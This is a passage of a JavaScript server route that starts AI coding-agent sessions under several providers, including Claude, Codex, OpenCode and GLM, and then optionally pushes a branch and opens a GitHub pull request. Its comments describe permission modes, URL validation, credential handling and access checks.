    const prompt = escapePeerWrapperTags(message.trim());
    if (provider === 'claude') {
      console.log('🤖 Starting Claude SDK session');

      await queryClaudeSDK(prompt, {
        projectPath: finalProjectPath,
        cwd: finalProjectPath,
        ...credentialOption,
        sessionId: sessionId || null,
        model: model,
        // Structured effort field (low|medium|high|xhigh|max|ultracode|auto).
        // Validated against the allowlist in mapCliOptionsToSDK; unknown values
        // are safely ignored there.
        effort: effort,
        permissionMode: 'bypassPermissions', // Bypass all permissions for API calls
        permissionExecution,
      }, writer);

    } else if (provider === 'codex') {
      console.log('🤖 Starting Codex SDK session');

      await queryCodex(prompt, {
        projectPath: finalProjectPath,
        cwd: finalProjectPath,
        ...credentialOption,
        sessionId: sessionId || null,
        model: model || providerModels.DEFAULT,
        // T-884: run autonomously (no approval prompts) but capped to the
        // workspace-write ceiling. Pinning 'acceptEdits' — NOT 'bypassPermissions' —
        // keeps this headless path at workspace-write even if the
        // CODEX_ALLOW_FULL_ACCESS escape hatch is ever enabled for another path.
        permissionMode: 'acceptEdits',
        // The rules follow the Claude and OpenCode branches: bypass, where deny/ask rules still apply (T-2261).
        [CODEX_POLICY_MODE]: 'bypassPermissions',
        permissionExecution,
      }, writer);
    } else if (provider === 'opencode') {
      console.log('Starting OpenCode CLI session');

      // B-1707 (owner ruling 2026-10-28): the same permission inputs the Claude branch
      // above passes, so OpenCode resolves to exactly the mode Claude would run under.
      await runPermissionExecutionAdapter(permissionExecution, () => spawnOpenCode(prompt, {
        projectPath: finalProjectPath,
        cwd: finalProjectPath,
        ...credentialOption,
        sessionId: sessionId || null,
        model: model || providerModels.DEFAULT,
        permissionMode: 'bypassPermissions',
        permissionExecution,
      }, writer));
    } else if (provider === 'glm') {
      // GL-8 (ADR-062): GLM runs through the OpenCode CARRIER (provider-prefixed
      // `glm/<model>`, carrier=true so opencode-cli.js takes its governed carrier
      // path: GL-5 governance gate + GL-3 baseURL allowlist + GL-6 loopback server +
      // env sanitize). The carrier flag is already asserted ON by the pre-flight
      // guard above, so reaching here means the surface is enabled.
      console.log('🧩 Starting GLM session via OpenCode carrier');

      const rawGlmModel = typeof model === 'string' ? model.trim() : '';
      const carrierModel = rawGlmModel
        ? (rawGlmModel.startsWith('glm/') ? rawGlmModel : `glm/${rawGlmModel}`)
        : undefined;

      await runPermissionExecutionAdapter(permissionExecution, () => spawnOpenCode(prompt, {
        projectPath: finalProjectPath,
        cwd: finalProjectPath,
        ...credentialOption,
        sessionId: sessionId || null,
        carrier: true,
        ...(carrierModel ? { model: carrierModel } : {}),
        // B-1707: same permission inputs as the Claude branch (owner ruling 2026-10-28).
        permissionMode: 'bypassPermissions',
        permissionExecution,
      }, writer));
    }
    assertAgentAccessCurrent(req, workspaceFence, false);

    // Handle GitHub branch and PR creation after successful agent completion
    let branchInfo = null;
    let prInfo = null;

    if (createBranch || createPR) {
      try {
        assertAgentAccessCurrent(req, workspaceFence, false);
        console.log('🔄 Starting GitHub branch/PR creation workflow...');

        // Get GitHub token
        const tokenToUse = githubToken || githubTokensDb.getActiveGithubToken(req.user.id);

        if (!tokenToUse) {
          throw new Error('GitHub token required for branch/PR creation. Please configure a GitHub token in settings.');
        }

        // Initialize Octokit
        const octokit = new Octokit({ auth: tokenToUse });

        // Get GitHub URL - either from parameter or from git remote.
        // SEC-GIT-URL: both sources go through the SAME strict validator; the
        // old `.includes('github.com')` here had the identical bypass as the
        // clone gate. `repoUrl` is then replaced by the CANONICAL rebuilt URL,
        // so everything downstream (`git push <url>`, authenticated through an
        // ephemeral askpass helper, never a token in the URL) only ever sees
        // https://github.com/<owner>/<repo>.git.
        let repoUrl;
        let owner;
        let repo;
        if (githubUrl) {
          ({ owner, repo, cloneUrl: repoUrl } = parseSafeGitHubUrl(githubUrl));
        } else {
          console.log('🔍 Getting GitHub URL from git remote...');
          let remoteUrl;
          try {
            assertAgentAccessCurrent(req, workspaceFence, false);
            remoteUrl = await getGitRemoteUrl(finalProjectPath);
            assertAgentAccessCurrent(req, workspaceFence, false);
          } catch (error) {
            if (error instanceof AgentAccessFenceError) throw error;
            throw new Error(`Failed to get GitHub remote URL: ${error.message}`);
          }
          try {
            ({ owner, repo, cloneUrl: repoUrl } = parseSafeGitHubRemote(remoteUrl));
          } catch {
            throw new Error('Project does not have a GitHub remote configured');
          }
          console.log(`✅ Found GitHub remote: ${repoUrl}`);
        }
        console.log(`📦 Repository: ${owner}/${repo}`);

        // Use provided branch name or auto-generate from message
        const finalBranchName = branchName || autogenerateBranchName(message);
        if (branchName) {
          console.log(`🌿 Using provided branch name: ${finalBranchName}`);

          // Validate custom branch name
          const validation = validateBranchName(finalBranchName);
          if (!validation.valid) {
            throw new Error(`Invalid branch name: ${validation.error}`);
          }
        } else {
          console.log(`🌿 Auto-generated branch name: ${finalBranchName}`);
        }

        if (createBranch) {
          // Create and checkout the new branch locally
          console.log('🔄 Creating local branch...');
          assertAgentAccessCurrent(req, workspaceFence, false);
          const checkoutProcess = spawn('git', hardenGitArgs(['checkout', '-b', finalBranchName]), {
            cwd: finalProjectPath,
            stdio: 'pipe'
          });

          await new Promise((resolve, reject) => {
            let stderr = '';
            checkoutProcess.stderr.on('data', (data) => { stderr += data.toString(); });
            checkoutProcess.on('close', (code) => {
              if (code === 0) {
                console.log(`✅ Created and checked out local branch '${finalBranchName}'`);
                resolve();
              } else {
                // Branch might already exist locally, try to checkout
                if (stderr.includes('already exists')) {
                  console.log(`ℹ️ Branch '${finalBranchName}' already exists locally, checking out...`);
                  try {
                    assertAgentAccessCurrent(req, workspaceFence, false);
                  } catch (error) {
                    reject(error);
                    return;
                  }
                  const checkoutExisting = spawn('git', hardenGitArgs(['checkout', finalBranchName]), {
                    cwd: finalProjectPath,
                    stdio: 'pipe'
                  });
                  checkoutExisting.on('close', (checkoutCode) => {
                    if (checkoutCode === 0) {
                      console.log(`✅ Checked out existing branch '${finalBranchName}'`);
                      resolve();
                    } else {
                      reject(new Error(`Failed to checkout existing branch: ${stderr}`));
                    }
                  });
                } else {
                  reject(new Error(`Failed to create branch: ${stderr}`));
                }
              }
            });
          });

          // Push the branch to remote.
          // The canonical repository URL and branch ref are the only operands.
          // Authentication is supplied through an ephemeral owner-only askpass
          // file, never through URL userinfo, argv, logs, or returned errors.
          console.log('🔄 Pushing branch to remote...');
          assertAgentAccessCurrent(req, workspaceFence, false);
          const pushResult = await pushGitHubBranch({
            repoUrl,
            token: tokenToUse,
            branchName: finalBranchName,
            cwd: finalProjectPath,
          });
          assertAgentAccessCurrent(req, workspaceFence, false);
          console.log(
            pushResult.reused
              ? `ℹ️ Branch '${finalBranchName}' already exists on remote, using existing branch`
              : `✅ Pushed branch '${finalBranchName}' to remote`,
          );

          // When we pushed via a token URL (no -u possible against a raw URL),
          // record the upstream against the clean `origin` remote so .git/config
          // tracks origin — never the token-embedded URL.
          if (tokenToUse) {
            try {
              assertAgentAccessCurrent(req, workspaceFence, false);
              await new Promise((resolve) => {
                const cfg = spawn('git', hardenGitArgs(['config', `branch.${finalBranchName}.remote`, 'origin']), { cwd: finalProjectPath, stdio: 'pipe' });
                cfg.on('close', () => resolve());
                cfg.on('error', () => resolve());
              });
              assertAgentAccessCurrent(req, workspaceFence, false);
              await new Promise((resolve) => {
                const cfg = spawn('git', hardenGitArgs(['config', `branch.${finalBranchName}.merge`, `refs/heads/${finalBranchName}`]), { cwd: finalProjectPath, stdio: 'pipe' });
                cfg.on('close', () => resolve());
                cfg.on('error', () => resolve());
              });
              assertAgentAccessCurrent(req, workspaceFence, false);
            } catch (error) {
              if (error instanceof AgentAccessFenceError) throw error;
              // Upstream tracking is best-effort; the push already succeeded.
            }
          }

          branchInfo = {
            name: finalBranchName,
            url: `https://github.com/${owner}/${repo}/tree/${finalBranchName}`
          };
        }

        if (createPR) {
          // Get commit messages to generate PR description
          console.log('🔄 Generating PR title and description...');
          assertAgentAccessCurrent(req, workspaceFence, false);
          const commitMessages = await getCommitMessages(finalProjectPath, 5);
          assertAgentAccessCurrent(req, workspaceFence, false);

          // Use the first commit message as the PR title, or fallback to the agent message
          const prTitle = commitMessages.length > 0 ? commitMessages[0] : message;

          // Generate PR body from commit messages
          let prBody = '## Changes\n\n';
          if (commitMessages.length > 0) {
            prBody += commitMessages.map(msg => `- ${msg}`).join('\n');
          } else {
            prBody += `Agent task: ${message}`;
          }
          prBody += '\n\n---\n*This pull request was automatically created by Nassaj.*';

          console.log(`📝 PR Title: ${prTitle}`);

          // Create the pull request
          console.log('🔄 Creating pull request...');
          assertAgentAccessCurrent(req, workspaceFence, false);
          prInfo = await createGitHubPR(octokit, owner, repo, finalBranchName, prTitle, prBody, 'main');
          assertAgentAccessCurrent(req, workspaceFence, false);
        }

        // Send branch/PR info in response
        if (stream) {
          if (branchInfo) {
            writer.send({
              type: 'github-branch',
              branch: branchInfo
            });
          }
          if (prInfo) {
            writer.send({
              type: 'github-pr',
              pullRequest: prInfo
            });
          }
        }

      } catch (error) {
        console.error('❌ GitHub branch/PR creation error:', error);

        // Send error but don't fail the entire request
        if (stream) {
          writer.send({
            type: 'github-error',
            error: error.message
          });
        }
        // Store error info for non-streaming response
        if (!stream) {
          branchInfo = { error: error.message };
          prInfo = { error: error.message };
        }
      }
    }

    // Handle response based on streaming mode. Mark completion FIRST so the
    // 'close' Node emits after res.end() is not mistaken for a disconnect.
    requestCompleted = true;
    assertAgentAccessCurrent(req, workspaceFence, false);
    if (stream) {
      // Streaming mode: end the SSE stream
      writer.end();
    } else {
      // Non-streaming mode: send filtered messages and token summary as JSON
      const assistantMessages = writer.getAssistantMessages();
      const tokenSummary = writer.getTotalTokens();

      const response = {
        success: true,
        sessionId: writer.getSessionId(),
        messages: assistantMessages,
        tokens: tokenSummary,
        projectPath: finalProjectPath,
        ...writer.turnCredential,
      };

      // Add branch/PR info if created
      if (branchInfo) {
        response.branch = branchInfo;
      }
      if (prInfo) {
        response.pullRequest = prInfo;
      }

      res.json(response);
    }

    // Clean up if requested
    if (cloneCreationReceipt) {
      if (cleanup) {
        const sessionIdForCleanup = writer.getSessionId();
        setTimeout(() => {
          void applyCloneRetentionPolicy(cloneCreationReceipt, {
            cleanup: true, sessionId: sessionIdForCleanup,
          }).catch((cleanupError) => reportScheduledCloneCleanupFailure(cleanupError));
        }, 5000);
      } else {
        await applyCloneRetentionPolicy(cloneCreationReceipt, { cleanup: false });
      }
    }

  } catch (error) {
    console.error('❌ External session error:', error);
    // The request is terminating here; suppress the disconnect path.
    requestCompleted = true;

    if (error instanceof AgentAccessFenceError) {
      if (cloneCreationReceipt) {
        const sessionIdForCleanup = writer ? writer.getSessionId() : null;
        try {
          await applyCloneRetentionPolicy(cloneCreationReceipt, {
            cleanup, sessionId: sessionIdForCleanup,
          });
        } catch (cleanupError) {
          if (!res.headersSent) {
            return res.status(500).json({
              error: 'Created repository cleanup failed',
              code: cleanupError?.code ?? 'CLONE_CLEANUP_FAILED',
              notStarted: false,
              effectState: 'outcome_unknown',
            });
          }
          console.error('[agent] created repository cleanup failed after access revocation:', cleanupError?.code);
        }
      }
      if (writer?.isSSEStreamWriter) writer.revokeAccess(error.code);
      if (!res.headersSent) return sendAgentFenceError(res, error);
      return;
    }

    // Clean up on error
    if (cloneCreationReceipt) {
      const sessionIdForCleanup = writer ? writer.getSessionId() : null;
      try {
        await applyCloneRetentionPolicy(cloneCreationReceipt, {
          cleanup, sessionId: sessionIdForCleanup,
        });
      } catch (cleanupError) {
        console.error('[agent] created repository cleanup failed after run failure:', cleanupError?.code);
        if (!res.headersSent) {
          return res.status(500).json({
            error: 'Created repository cleanup failed',
            code: cleanupError?.code ?? 'CLONE_CLEANUP_FAILED',
          });
        }
      }
    }

    const refusedCredential = credentialRefusalBody(error);
    if (refusedCredential && !res.headersSent) return res.status(409).json(refusedCredential);

    if (stream) {
      // For streaming, send error event and stop
      if (!writer) {
        // Set up SSE headers if not already done
        res.setHeader('Content-Type', 'text/event-stream');
        res.setHeader('Cache-Control', 'no-cache');
        res.setHeader('Connection', 'keep-alive');
        res.setHeader('X-Accel-Buffering', 'no');
        writer = new SSEStreamWriter(res, req.user.id, req.user);
      }

      if (!res.writableEnded) {
        writer.send({
          type: 'error',
          error: error.message,
          message: `Failed: ${error.message}`
        });
        writer.end();
      }
    } else if (!res.headersSent) {
      res.status(500).json({
        success: false,
        error: error.message
      });
    }
  }
}));

export default router;
